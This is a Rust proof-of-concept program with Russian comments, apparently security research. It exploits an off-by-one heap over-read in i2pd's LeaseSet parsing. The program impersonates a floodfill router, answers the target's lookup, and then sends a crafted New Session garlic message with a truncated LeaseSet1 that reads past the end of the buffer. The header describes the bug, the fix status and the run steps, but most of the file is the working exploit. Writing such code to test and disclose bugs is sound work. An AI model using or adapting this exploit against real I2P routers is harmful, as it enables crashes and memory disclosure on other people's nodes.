//! POC: i2pd-*destination* читает один байт за концом garlic-payload'а
//! в `LeaseSet::ExtractExpirationTimestamp` (`LeaseSet.cpp:188`).
//!
//! ## Баг
//!
//! `LeaseSet::ExtractExpirationTimestamp` проверяет
//! `if (size > len) return 0;`, а затем читает `buf[size]`. При
//! `size == len` это чтение ровно на 1 байт за концом буфера; нужно
//! `size >= len`. Функция вызывается из `IsNewer` до какой-либо
//! валидации (`Destination.cpp:436`), поэтому усечённый `LeaseSet` (type 1)
//! доходит до парсера.
//!
//! ## Почему это видно под `ASan`
//!
//! В отличие от LS2 (`buf[-1]`, который в сетевом пути всегда прикрыт
//! байтом store type), здесь чтение выходит за **логический** конец
//! сообщения. Если сообщение приходит как New Session (NS) на destination,
//! i2pd расшифровывает garlic в `std::vector<uint8_t> payload(len - 16)`
//! (`ECIESX25519AEADRatchetSession.cpp:376`) — буфер точного размера.
//! Достаточно, чтобы вредоносный `DatabaseStore` был последним блоком
//! garlic-payload'а: `buf[size]` попадает ровно в красную зону `ASan`.
//!
//! ## Схема
//!
//! 1. POC подключается к i2pd по SSU2 и объявляет себя **флудфиллом**
//!    (`f` в caps, опубликованный SSU2v4-адрес). Нужен ровно один путь —
//!    `GetClosestFloodfill` для нашего фейкового destination'а D.
//! 2. Клиентский destination i2pd C (HTTP-прокси, zero-hop туннели)
//!    просит у нас `LeaseSet` D: `DatabaseLookup` с одноразовым ключом и
//!    тегом. Мы отвечаем `DatabaseStore`'ом.
//! 3. i2pd инициирует NS к D. В NS он прикладывает **свой** `LeaseSet2`
//!    кловом `DatabaseStore` — оттуда мы берём lease C. Static-ключ C
//!    берём **из самого NS** (`res.remote_static`), а не из LS2: в LS2
//!    первой key section может лежать другой тип ключа (см. ниже).
//! 4. Мы сами инициируем NS к C (Alice = мы, Bob = i2pd) и кладём в
//!    garlic-payload два `DatabaseStore`-клова:
//!    - валидный `LeaseSet` (type 1) — i2pd кладёт его в
//!      `m_RemoteLeaseSets`;
//!    - его же префикс без байта `num` — на нём `IsNewer` читает
//!      `buf[size]` за концом вектора.
//! 5. NS доставляется через lease C (`TunnelGateway`), i2pd расшифровывает
//!    его в вектор точного размера и падает в `ASan`.
//!
//! ## Замечание про LS2
//!
//! `LeaseSet2::VerifySignature` делает `buf[-1]` (находка 15), но в любом
//! сетевом пути перед данными `LeaseSet2` лежит байт store type
//! (`DatabaseStore` / внутренний слой encrypted LS2), поэтому `buf[-1]`
//! указывает на валидную память. Этот POC бьёт именно по LS1.
//!
//! ## Статус
//!
//! - до `b8936035` — POC приводит к `ASan` `heap-buffer-overflow` на
//!   `LeaseSet.cpp:188`;
//! - `b8936035` (`don't parse LeaseSet1 came from ECIESx25519 session`) —
//!   LS1 с ECIES-сессии дропается до `IsNewer`, POC `ASan` не вызывает;
//!   в логе `Destination: LeaseSet1 received from ECIESx25519 session` и
//!   `Destination: New remote LeaseSet failed`. Сам off-by-one в
//!   `ExtractExpirationTimestamp` при этом не исправлен (фаззер
//!   `fuzz_leaseset_v1` продолжает его ловить).
//!
//! ## Запуск
//!
//! ```text
//! UU_I2P_LIVE_RI=~/.local/opt/i2pd-uu/datadir/router.info \
//! UU_I2P_LIVE_SSU2=127.0.0.1:12345 \
//!     cargo run --example uu-i2p-poc-i2pd-lease-set1-oob
//! ```
//!
//! Пример печатает b32-адрес и готовую команду `curl` через HTTP-прокси
//! i2pd (`127.0.0.1:4445`) — её надо выполнить в другом терминале, это и
//! есть триггер: без запроса к адресу i2pd не полезет за `LeaseSet`.
//!
//! ## Тонкости, на которых POC уже спотыкался
//!
//! - **Адрес в RI обязан совпадать с фактическим endpoint'ом сессии.**
//!   i2pd рвёт `SessionConfirmed`, если опубликованный хост не равен
//!   адресу, с которого пришла сессия (`SSU2Session.cpp:1400`, лог
//!   `SSU2: Host mismatch between published address ... and actual
//!   endpoint ...`). Поэтому мы публикуем **loopback** — то же, куда
//!   i2pd отвечает. Loopback проходит только потому, что в конфиге
//!   тестового i2pd `reservedrange = false`
//!   (`Transports::IsInReservedRange` = `IsCheckReserved() && ...`).
//! - **netDb тестового i2pd надо чистить** перед прогоном: в
//!   `m_Floodfills` не должно быть чужих/устаревших роутеров, иначе
//!   `GetClosestFloodfill` выберет не нас. Это делает `run-ssu2.sh`
//!   (`rm -rf datadir/netDb datadir/peerProfiles`); `UU_I2P_KEEP_NETDB=1`
//!   отключает очистку.
//! - **Static-ключ C нельзя брать из первой key section LS2.** i2pd с
//!   `OPENSSL_PQ` кладёт первой `EciesMlKem768X25519Aead` (32 байта),
//!   затем `EciesX25519Aead` и `ElGamal`. Для classic-X25519 NS нужен
//!   ключ из секции `EciesX25519Aead` — он же `res.remote_static` из NS.
//!   `LeaseSet2::encryption_key()` в `uu-i2p` возвращает первую секцию,
//!   поэтому в POC она не используется.
//! - **ASan-отчёт легко потерять.** `RUN.sh` запускает
//!   `./run-ssu2.sh 2>&1 | tee /tmp/opencode/i2pd-ssu2.log` в цикле:
//!   после падения i2pd `tee` обрезает лог при следующем старте (через
//!   ~3 с). Отчёт надо копировать сразу, например watcher'ом:
//!   `while ! grep -aq AddressSanitizer /tmp/opencode/i2pd-ssu2.log; do
//!   sleep 0.1; done; cp ...`.
//!
//! Логи i2pd: `grep -a "LeaseSet\|DatabaseLookup\|AddressSanitizer"
//! /tmp/opencode/i2pd-ssu2.log | tail`.

use std::net::{IpAddr, Ipv4Addr, SocketAddr};
use std::time::{Duration, SystemTime, UNIX_EPOCH};

use tokio::net::UdpSocket;
use tokio::time::{Instant, timeout};
use tracing::{info, warn};
use tracing_subscriber::{EnvFilter, fmt};

use uu_i2p::{
    EciesGarlicClove, I2PTag, IdentHash,
    config::{DEFAULT_NET_ID, DEFAULT_VERSION},
    crypto::{I2PX25519Keys, NoiseSymmetricState, init_noise_n_state},
    database_lookup::DatabaseLookup,
    database_store::DatabaseStore,
    ecies_destination::EciesGarlicDestination,
    ecies_ratchet::{RatchetSession, wrap_symmetric_message},
    error::{I2PError, Result},
    garlic_block::{GarlicBlock, parse_blocks, serialize_blocks},
    garlic_body::GarlicBody,
    i2np::I2npMessageType,
    i2np_message::I2npMessage,
    lease::Lease,
    lease_set::{ENCRYPTION_KEY_SIZE, LeaseSet},
    lease_set2::LeaseSet2,
    private_keys::I2PPrivateKeys,
    router_info::{FullRouterInfo, RouterInfo, RouterInfoCaps, ri_caps},
    router_info_address::I2PAddress,
    ssu2_pool::{Ssu2Event, Ssu2Local, Ssu2Pool},
    tunnel_messages::TunnelGatewayBody,
};

/// Сколько секунд ждём всей истории (запрос LS → NS → наши сообщения).
const DEFAULT_TIMEOUT_SECS: u64 = 120;

/// Время жизни нашего LS и lease, секунды.
///
/// i2pd отвергает LS/lease, истекающие позже `now + 12 минут`
/// (`LEASESET_EXPIRATION_TIME_THRESHOLD`), поэтому 10 минут — с запасом.
const LEASE_TTL_SECS: u64 = 600;

fn now_ms() -> u64 {
    u64::try_from(
        SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .expect("system clock before epoch")
            .as_millis(),
    )
    .expect("milliseconds since epoch exceed u64")
}

fn now_secs() -> u32 {
    u32::try_from(now_ms() / 1000).unwrap_or(u32::MAX)
}

fn init_tracing() {
    let _ = fmt()
        .with_env_filter(EnvFilter::from_default_env())
        .try_init();
}

/// Первые 8 байт ключа в hex — для логов.
fn hex8(bytes: &[u8; 32]) -> String {
    use std::fmt::Write as _;
    let mut out = String::with_capacity(16);
    for b in &bytes[..8] {
        let _ = write!(out, "{b:02x}");
    }
    out
}

/// Первые до 8 байт произвольного среза в hex — для логов.
fn hex8_prefix(bytes: &[u8]) -> String {
    use std::fmt::Write as _;
    let mut out = String::with_capacity(16);
    for b in bytes.iter().take(8) {
        let _ = write!(out, "{b:02x}");
    }
    out
}

/// `[u8; 32]` из среза (для ключей `I2PPrivateKeys`).
fn array32(bytes: &[u8]) -> [u8; 32] {
    bytes.try_into().expect("expected 32 bytes")
}

struct Args {
    ri_path: String,
    addr_override: Option<SocketAddr>,
}

fn parse_args() -> Args {
    let ri_path = std::env::args()
        .nth(1)
        .or_else(|| std::env::var("UU_I2P_LIVE_RI").ok());
    let Some(ri_path) = ri_path else {
        eprintln!(
            "usage: uu-i2p-poc-i2pd-lease-set1-oob <router.info> [host:port]\n\
             \n\
             (или UU_I2P_LIVE_RI=/path/to/router.info, UU_I2P_LIVE_SSU2=host:port)"
        );
        std::process::exit(1);
    };
    let addr_override = std::env::args()
        .nth(2)
        .or_else(|| std::env::var("UU_I2P_LIVE_SSU2").ok())
        .map(|s| s.parse::<SocketAddr>().expect("host:port"));
    Args {
        ri_path,
        addr_override,
    }
}

/// Ждёт `Established`, попутно логируя прочие события.
async fn wait_established(pool: &Ssu2Pool) -> IdentHash {
    let deadline = Instant::now() + Duration::from_secs(20);
    loop {
        let remaining = deadline.saturating_duration_since(Instant::now());
        match timeout(remaining, pool.next_event())
            .await
            .expect("timeout waiting for Established")
            .expect("pool event")
        {
            Ssu2Event::Established { ident, .. } => return ident,
            Ssu2Event::Disconnected { ident } => panic!("disconnected from {}", ident.to_base64()),
            other => info!(?other, "event (before Established)"),
        }
    }
}

/// Расшифровывает роутерный ECIES-garlic (Noise «N»), которым i2pd
/// отправляет `DatabaseLookup` флудфиллу.
///
/// `static_priv`/`static_pub` — ключ шифрования *identity* роутера (не
/// SSU2-статик): i2pd берёт его из `RouterInfo`.
fn decrypt_router_garlic(
    static_priv: &[u8; 32],
    static_pub: &[u8; 32],
    wire: &[u8],
) -> Result<Vec<u8>> {
    if wire.len() < 32 + 16 {
        return Err(I2PError::InvalidLength {
            expected: 48,
            got: wire.len(),
        });
    }
    let mut aepk = [0u8; 32];
    aepk.copy_from_slice(&wire[..32]);

    let mut noise = NoiseSymmetricState::new(&[0u8; 32], &[0u8; 32], static_pub);
    init_noise_n_state(&mut noise, static_pub);
    noise.mix_hash(&aepk);
    let keys = I2PX25519Keys::from_private(static_priv, Some(static_pub));
    let shared = keys
        .agree(&aepk)
        .ok_or(I2PError::Malformed("poc: x25519 agree failed"))?;
    noise.mix_key(&shared);

    let mut plain = vec![0u8; wire.len() - 32 - 16];
    let len = noise.decrypt(&wire[32..], &mut plain)?;
    plain.truncate(len);
    Ok(plain)
}

/// Состояние POC: SSU2-пул, наш destination и его `LeaseSet`.
struct Poc {
    pool: Ssu2Pool,
    dest: EciesGarlicDestination,
    dest_ident: IdentHash,
    dest_ls: LeaseSet2,
    /// Статическая пара нашего destination'а — нужна, чтобы самим
    /// инициировать NS к i2pd (`RatchetSession::new_initiator`).
    dest_static_priv: [u8; 32],
    dest_static_pub: [u8; 32],
    router_priv: [u8; 32],
    router_pub: [u8; 32],
    /// `IdentHash` нашего роутера — gateway для lease в поддельном LS1.
    router_ident: IdentHash,
}

impl Poc {
    /// Отправляет garlic-wire через `TunnelGateway` на lease пира.
    async fn send_tunneled(&self, lease: &Lease, wire: Vec<u8>) -> Result<()> {
        let garlic = I2npMessage::new(I2npMessageType::Garlic, GarlicBody::new(wire).to_buffer()?);
        let gw = TunnelGatewayBody {
            tunnel_id: lease.tunnel_id,
            data: garlic.to_buffer()?,
        };
        self.pool
            .send_to(
                &lease.tunnel_gateway,
                I2npMessage::new(I2npMessageType::TunnelGateway, gw.to_buffer()?),
            )
            .await
    }

    /// Обрабатывает garlic от роутера i2pd: ждём `DatabaseLookup` за
    /// нашим `LeaseSet` и отвечаем `DatabaseStore`'ом.
    ///
    /// Ответ на lookup — не финал: после него i2pd добавляет LS
    /// (`Destination: New remote LeaseSet added`), поднимает поток к нам
    /// и шлёт NS, поэтому цикл событий должен продолжать работать.
    async fn handle_router_garlic(&self, payload: &[u8]) -> Result<()> {
        let body = GarlicBody::from_buffer(payload)?;
        let plain = decrypt_router_garlic(&self.router_priv, &self.router_pub, &body.payload)?;
        for block in parse_blocks(&plain)? {
            let GarlicBlock::EciesGarlicClove(clove) = block else {
                continue;
            };
            if clove.message_type != I2npMessageType::DatabaseLookup {
                continue;
            }
            let lookup = DatabaseLookup::from_buffer(&clove.payload)?;
            println!(
                "DatabaseLookup: key={} from={} reply_tunnel={:?} excluded={}",
                lookup.key.to_base32(),
                lookup.from.to_base64(),
                lookup.reply_tunnel_id,
                lookup.excluded.len()
            );
            if lookup.key != self.dest_ident {
                println!("  ищут не нас — пропускаем");
                continue;
            }
            self.answer_lookup(&lookup).await?;
            println!("  ждём NS от destination'а i2pd…");
            return Ok(());
        }
        println!("garlic от роутера без нужного нам DatabaseLookup — пропускаем");
        Ok(())
    }

    /// Отвечает на `DatabaseLookup` нашим `LeaseSet2`.
    async fn answer_lookup(&self, lookup: &DatabaseLookup) -> Result<()> {
        let Some(enc) = &lookup.encrypted_reply else {
            return Err(I2PError::Malformed(
                "poc: DatabaseLookup without encrypted reply",
            ));
        };
        let Some(tag_bytes) = enc.tags.first() else {
            return Err(I2PError::Malformed("poc: DatabaseLookup without reply tag"));
        };
        let tag = u64::from_le_bytes(
            <[u8; 8]>::try_from(tag_bytes.as_slice())
                .map_err(|_| I2PError::Malformed("poc: reply tag must be 8 bytes"))?,
        );

        let store = DatabaseStore::new_lease_set2(self.dest_ident, self.dest_ls.to_buffer()?);
        let store_msg = I2npMessage::new(I2npMessageType::DatabaseStore, store.to_buffer()?);
        let clove = EciesGarlicClove::wrap_local(&store_msg)?;
        let wire = wrap_symmetric_message(&enc.session_key, tag, &[clove])?;

        let garlic = I2npMessage::new(I2npMessageType::Garlic, GarlicBody::new(wire).to_buffer()?);
        let total = garlic.total_len();
        let Some(tunnel_id) = lookup.reply_tunnel_id else {
            println!("  reply без туннеля — отвечаем прямым Garlic");
            self.pool.send_to(&lookup.from, garlic).await?;
            println!("  LeaseSet отправлен ({total} байт)");
            return Ok(());
        };
        let gw = TunnelGatewayBody {
            tunnel_id,
            data: garlic.to_buffer()?,
        };
        self.pool
            .send_to(
                &lookup.from,
                I2npMessage::new(I2npMessageType::TunnelGateway, gw.to_buffer()?),
            )
            .await?;
        println!("  LeaseSet2 отправлен в reply-туннель {tunnel_id} ({total} байт)");
        Ok(())
    }

    /// Обрабатывает `TunnelGateway` от i2pd: дожидаемся его NS, из
    /// приложенного `LeaseSet2` берём static-ключ и lease, после чего
    /// **сами** инициируем NS к destination'у i2pd с двумя
    /// `DatabaseStore`-кловами (валидный LS1 и его усечённый префикс).
    ///
    /// `true`, если вредоносный NS отправлен.
    async fn handle_gateway(&mut self, payload: &[u8]) -> Result<bool> {
        let gw = TunnelGatewayBody::from_buffer(payload)?;
        let inner = I2npMessage::from_buffer(&gw.data)?;
        println!(
            "TunnelGateway: tunnel_id={} внутри {:?} {} байт",
            gw.tunnel_id,
            inner.message_type(),
            inner.payload().len()
        );
        if inner.message_type() != I2npMessageType::Garlic {
            return Ok(false);
        }
        let body = GarlicBody::from_buffer(inner.payload())?;
        let res = self.dest.handle_message(&body.payload)?;
        println!(
            "ECIES: remote_static=…{} needs_reply={} terminated={} cloves={}",
            hex8(&res.remote_static),
            res.needs_reply,
            res.terminated,
            res.blocks.len()
        );
        if !res.needs_reply {
            println!("  это не NS — ждём дальше");
            return Ok(false);
        }
        let Some(lease) = Self::i2pd_lease(&res.blocks)? else {
            warn!("в NS не было приложенного LeaseSet i2pd — некуда отвечать");
            return Ok(false);
        };
        // Static-ключ i2pd берём из самого NS: это ровно тот ключ, которым
        // i2pd расшифрует наш NS. Ключ из LS2 может не совпасть (например,
        // если в key sections первой лежит не та крипто-схема).
        let c_static = res.remote_static;
        println!(
            "i2pd destination: NS static=…{} lease={} tunnel={}",
            hex8(&c_static),
            lease.tunnel_gateway.to_base64(),
            lease.tunnel_id
        );

        // 1. Валидный LeaseSet (type 1). i2pd положит его в
        //    m_RemoteLeaseSets; ключ — ident hash нашей LS1-identity.
        let ls1_keys = I2PPrivateKeys::generate_default()?;
        let ls1 = LeaseSet::from_keys(
            &ls1_keys,
            vec![Lease::new(
                self.router_ident,
                rand::random::<u32>() | 1,
                (u64::from(now_secs()) + LEASE_TTL_SECS) * 1000,
            )],
        )?;
        let ls1_bytes = ls1.to_buffer()?;
        let ls1_key = *ls1.ident_hash();

        // 2. Тот же LS1 без байта `num`: ровно
        //    identity.full_len + 256 + signing_pubkey_len байт.
        //    На нём ExtractExpirationTimestamp читает buf[size] за концом.
        let trunc_len = ls1.identity().full_len()
            + ENCRYPTION_KEY_SIZE
            + ls1.identity().signing_public_key_len()?;
        let truncated = ls1_bytes
            .get(..trunc_len)
            .ok_or(I2PError::Malformed(
                "poc: LS1 shorter than truncated prefix",
            ))?
            .to_vec();
        println!(
            "LS1: {} байт, усечённый префикс {} байт (OOB read на buf[{trunc_len}])",
            ls1_bytes.len(),
            truncated.len()
        );

        let valid = DatabaseStore::new_lease_set(ls1_key, ls1_bytes);
        let valid_msg = I2npMessage::new(I2npMessageType::DatabaseStore, valid.to_buffer()?);
        let valid_clove = EciesGarlicClove::wrap_local(&valid_msg)?;

        let bad = DatabaseStore::new_lease_set(ls1_key, truncated);
        let bad_msg = I2npMessage::new(I2npMessageType::DatabaseStore, bad.to_buffer()?);
        let bad_clove = EciesGarlicClove::wrap_local(&bad_msg)?;

        // 3. Оба клова в одном garlic-payload'е: последний блок должен
        //    заканчиваться ровно на конце расшифрованного вектора.
        let garlic_payload = serialize_blocks(&[
            GarlicBlock::EciesGarlicClove(valid_clove),
            GarlicBlock::EciesGarlicClove(bad_clove),
        ])?;

        let our_static =
            I2PX25519Keys::from_private(&self.dest_static_priv, Some(&self.dest_static_pub));
        let mut session = RatchetSession::new_initiator(our_static, c_static);
        let ns = session.create_new_session_message(&garlic_payload)?;
        println!("вредоносный NS: {} байт → lease i2pd", ns.len());
        self.send_tunneled(&lease, ns).await?;
        Ok(true)
    }

    /// Достаёт lease i2pd из приложенного к NS `DatabaseStore`-клова с
    /// его `LeaseSet2`. Ключ берём из NS, здесь только печатаем key
    /// sections — для диагностики.
    fn i2pd_lease(blocks: &[EciesGarlicClove]) -> Result<Option<Lease>> {
        for clove in blocks {
            println!(
                "  clove: {:?} {} байт",
                clove.message_type,
                clove.payload.len()
            );
            if clove.message_type != I2npMessageType::DatabaseStore {
                continue;
            }
            let store = DatabaseStore::from_buffer(&clove.payload)?;
            let ls = LeaseSet2::from_buffer(&store.payload_decoded()?, u64::from(now_secs()))?;
            println!(
                "  LeaseSet2 i2pd: {} lease(ов), expires={}s",
                ls.leases().len(),
                ls.expires()
            );
            for section in ls.key_sections() {
                println!(
                    "    key section: {:?}, {} байт, …{}",
                    section.key_type,
                    section.key.len(),
                    hex8_prefix(&section.key)
                );
            }
            for l in ls.leases() {
                println!(
                    "    lease: gateway={} tunnel={} end={}ms",
                    l.tunnel_gateway.to_base64(),
                    l.tunnel_id,
                    l.end_date_ms
                );
            }
            if let Some(lease) = ls.leases().first() {
                return Ok(Some(*lease));
            }
        }
        Ok(None)
    }

    /// Крутит события пула до победы или таймаута.
    async fn run(&mut self, secs: u64) -> Result<()> {
        let deadline = Instant::now() + Duration::from_secs(secs);
        loop {
            let remaining = deadline.saturating_duration_since(Instant::now());
            if remaining.is_zero() {
                println!("Таймаут: i2pd так и не дошёл до NS. Проверь лог i2pd.");
                return Ok(());
            }
            let event = match timeout(remaining, self.pool.next_event()).await {
                Ok(Ok(event)) => event,
                Ok(Err(e)) => return Err(e),
                Err(_) => {
                    println!("Таймаут: i2pd так и не дошёл до NS. Проверь лог i2pd.");
                    return Ok(());
                }
            };
            match event {
                Ssu2Event::Message { from, message } => {
                    println!(
                        "I2NP от {}: {:?} {} байт",
                        from.to_base64(),
                        message.message_type(),
                        message.payload().len()
                    );
                    let done = match message.message_type() {
                        I2npMessageType::Garlic => {
                            self.handle_router_garlic(message.payload()).await?;
                            false
                        }
                        I2npMessageType::TunnelGateway => {
                            self.handle_gateway(message.payload()).await?
                        }
                        _ => false,
                    };
                    if done {
                        return Ok(());
                    }
                }
                Ssu2Event::Disconnected { ident } => {
                    println!("i2pd закрыл сессию с {}", ident.to_base64());
                    return Ok(());
                }
                other => info!(?other, "event"),
            }
        }
    }
}

/// Готовое к работе состояние: пул уже слушает, destination и LS собраны.
struct Prepared {
    poc: Poc,
    ri_bytes: Vec<u8>,
    addr_override: Option<SocketAddr>,
    i2pd: IdentHash,
}

/// Наш `RouterInfo` — флудфилл с published SSU2v4-адресом на loopback.
///
/// Loopback здесь не лень, а необходимость: i2pd рвёт `SessionConfirmed`,
/// если опубликованный хост не равен адресу, с которого пришла сессия
/// (`SSU2Session.cpp:1400`, «Host mismatch»), а сессия у нас идёт через
/// 127.0.0.1. Loopback считается допустимым published-хостом только
/// потому, что в конфиге тестового i2pd `reservedrange = false`
/// (`Transports::IsInReservedRange` = `IsCheckReserved() && ...`).
/// Без published IPv4 i2pd не признает нас флудфиллом
/// (`RouterInfo::IsEligibleFloodfill`), а нам нужно ровно это: чтобы он
/// спросил у нас `LeaseSet` через `GetClosestFloodfill`.
///
/// `RouterConfig` тут не подходит: он намеренно запрещает публиковать
/// loopback (для настоящего роутера это бессмысленный адрес), поэтому
/// `RouterInfo` собираем сами.
///
/// # Errors
///
/// Ошибки генерации ключей, сборки и сериализации `RouterInfo`, разбора
/// его в [`Ssu2Local::new`].
fn build_local(
    port: u16,
    static_keys: I2PX25519Keys,
    intro_key: [u8; 32],
) -> Result<(Ssu2Local, I2PPrivateKeys)> {
    let keys = I2PPrivateKeys::generate_default()?;
    let address = I2PAddress::ssu2_published(
        IpAddr::V4(Ipv4Addr::LOCALHOST),
        port,
        I2PTag::from_array(*static_keys.public_key()),
        I2PTag::from_array(intro_key),
    );
    let caps = RouterInfoCaps {
        bits: ri_caps::FLOODFILL,
        ..RouterInfoCaps::default()
    };
    let body = RouterInfo::builder()
        .timestamp(now_ms())
        .add_address(address)
        .caps(caps)
        .version(DEFAULT_VERSION)
        .net_id(i32::from(DEFAULT_NET_ID))
        .build();
    let ri_bytes = FullRouterInfo::from_keys(&keys, body)?.to_buffer()?;
    let local = Ssu2Local::new(static_keys, intro_key, ri_bytes, DEFAULT_NET_ID, false)?;
    Ok((local, keys))
}

/// Собирает ключи, `RouterInfo` (флудфилл с published-адресом),
/// фейковый destination и его `LeaseSet`.
async fn prepare(args: &Args) -> Prepared {
    let ri_bytes = std::fs::read(&args.ri_path).expect("read RouterInfo");
    let remote_ri = FullRouterInfo::from_buffer(&ri_bytes).expect("parse RouterInfo");
    let i2pd = *remote_ri.ident_hash();

    let socket = UdpSocket::bind("127.0.0.1:0").await.expect("bind udp");
    let local_addr = socket.local_addr().expect("local_addr");
    let static_keys = I2PX25519Keys::generate();
    let intro: [u8; 32] = rand::random();
    let (local, router_keys) =
        build_local(local_addr.port(), static_keys, intro).expect("build our RouterInfo");
    let router_priv = array32(router_keys.crypto_private());
    let router_pub = array32(
        router_keys
            .public()
            .encryption_public_key()
            .expect("router encryption key"),
    );
    let ours = *router_keys.public().ident_hash();
    let pool = Ssu2Pool::with_socket(socket, local).expect("Ssu2Pool");

    // Destination и его LeaseSet: lease указывает на нас (gateway = наш
    // роутер), tunnelID произвольный — TunnelGateway мы разбираем сами.
    let dest_keys = I2PPrivateKeys::generate_default().expect("generate dest keys");
    let dest_ident = *dest_keys.public().ident_hash();
    let dest_static_priv = array32(dest_keys.crypto_private());
    let dest_static_pub = array32(
        dest_keys
            .public()
            .encryption_public_key()
            .expect("dest encryption key"),
    );
    let dest_static = I2PX25519Keys::from_private(&dest_static_priv, Some(&dest_static_pub));
    let tunnel_id = rand::random::<u32>() | 1;
    let dest_ls = LeaseSet2::builder()
        .published_timestamp(now_secs())
        .expires(u16::try_from(LEASE_TTL_SECS).expect("lease ttl"))
        .add_lease(Lease::new(
            ours,
            tunnel_id,
            (u64::from(now_secs()) + LEASE_TTL_SECS) * 1000,
        ))
        .build(&dest_keys)
        .expect("build LeaseSet2");

    println!("Наш роутер:      {}", ours.to_base64());
    println!("Наш destination: {}", dest_ident.to_base64());
    println!("Адрес:           {}.b32.i2p", dest_ident.to_base32());
    println!(
        "Lease:           gateway={} tunnel={tunnel_id}",
        ours.to_base64()
    );
    println!("Published:       {}:{}", local_addr.ip(), local_addr.port());
    println!();
    println!("=== Триггер: попросить i2pd сходить на наш destination ===");
    println!(
        "curl -x http://127.0.0.1:4445 --max-time 20 http://{}.b32.i2p/",
        dest_ident.to_base32()
    );
    println!();

    Prepared {
        poc: Poc {
            pool,
            dest: EciesGarlicDestination::new(dest_static),
            dest_ident,
            dest_ls,
            dest_static_priv,
            dest_static_pub,
            router_priv,
            router_pub,
            router_ident: ours,
        },
        ri_bytes,
        addr_override: args.addr_override,
        i2pd,
    }
}

/// Что должно появиться в логе i2pd, если POC сработал.
fn print_expectations() {
    println!();
    println!("=== Что должно быть в логе i2pd ===");
    println!("--- до b8936035 (уязвимая сборка) ---");
    println!("Destination: New remote LeaseSet added   <-- валидный LS1 принят");
    println!("ERROR: AddressSanitizer: heap-buffer-overflow ...");
    println!("  #0 i2p::data::LeaseSet::ExtractExpirationTimestamp LeaseSet.cpp:188");
    println!("  #1 i2p::data::LeaseSet::IsNewer LeaseSet.cpp:205");
    println!("  #2 i2p::data::LeaseSetDestination::HandleDatabaseStoreMessage Destination.cpp:436");
    println!();
    println!("--- b8936035+ (фикс) ---");
    println!("Destination: LeaseSet1 received from ECIESx25519 session");
    println!("Destination: New remote LeaseSet failed");
    println!("(ASan нет: LS1 с сессии дропается до IsNewer)");
    println!();
    println!(
        "grep -a \"LeaseSet\\|AddressSanitizer\\|DatabaseLookup\" /tmp/opencode/i2pd-ssu2.log | tail"
    );
}

#[tokio::main]
async fn main() {
    init_tracing();
    let args = parse_args();
    println!("=== POC: i2pd-destination + LeaseSet1 off-by-one (OOB read) ===");
    println!("RouterInfo i2pd: {}", args.ri_path);
    let Prepared {
        mut poc,
        ri_bytes,
        addr_override,
        i2pd,
    } = prepare(&args).await;

    let ident = timeout(Duration::from_secs(20), async {
        match addr_override {
            Some(addr) => poc.pool.connect_to(&ri_bytes, addr).await,
            None => poc.pool.connect(&ri_bytes).await,
        }
    })
    .await
    .expect("connect timeout")
    .expect("connect failed");
    assert_eq!(ident, i2pd, "connected to a different router");
    let _ = wait_established(&poc.pool).await;
    println!("SSU2: соединение с i2pd установлено, ждём запрос LeaseSet'а...");

    if let Err(e) = poc.run(DEFAULT_TIMEOUT_SECS).await {
        eprintln!("ошибка: {e}");
        std::process::exit(1);
    }
    let _ = poc.pool.close(&i2pd).await;
    print_expectations();
}
